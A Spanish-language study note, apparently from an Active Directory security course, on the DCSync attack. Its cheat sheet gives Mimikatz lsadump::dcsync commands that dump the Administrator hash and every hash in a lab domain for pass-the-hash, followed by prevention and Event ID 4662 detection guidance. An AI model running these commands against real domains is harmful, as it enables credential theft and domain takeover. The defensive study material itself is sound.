---
tags:
  - activedirectory
  - dcsync
  - mimikatz
  - credentials
---
## Conceptos Clave (TL;DR)

- **DCSync**: suplantar a un DC y pedir la replicación de hashes a otro DC. Funciona desde un usuario o equipo con los permisos:
  - `Replicating Directory Changes`
  - `Replicating Directory Changes All`
- Con el hash obtenido se hace **pass-the-hash** contra cualquier DC.

## Herramientas Clave

| Herramienta | Uso |
|---|---|
| Mimikatz | `lsadump::dcsync` |

## Cheat Sheet de Comandos

```cmd
:: Lanzar una shell como el usuario con permisos de replicación
runas /user:eagle\rocky cmd.exe

:: Dump de un usuario concreto
mimikatz # lsadump::dcsync /domain:eagle.local /user:Administrator

:: Dump de todo el dominio
mimikatz # lsadump::dcsync /domain:eagle.local /all
```

## Prevención

- No se puede prevenir out-of-the-box (la replicación es una operación normal entre DCs).
- Única opción: un **RPC Firewall** (zeronetworks) que solo permita replicación desde DCs.

## Detección (logs)

- Cada replicación genera **Event ID 4662**. Alertar si el iniciador **no** es un DC.
- Evitar FPs exigiendo que el evento contenga la property `1131f6aa-...` o `1131f6ad-...` (DS-Replication-Get-Changes[-All]) y whitelisteando servicios legítimos como **Azure AD Connect**.
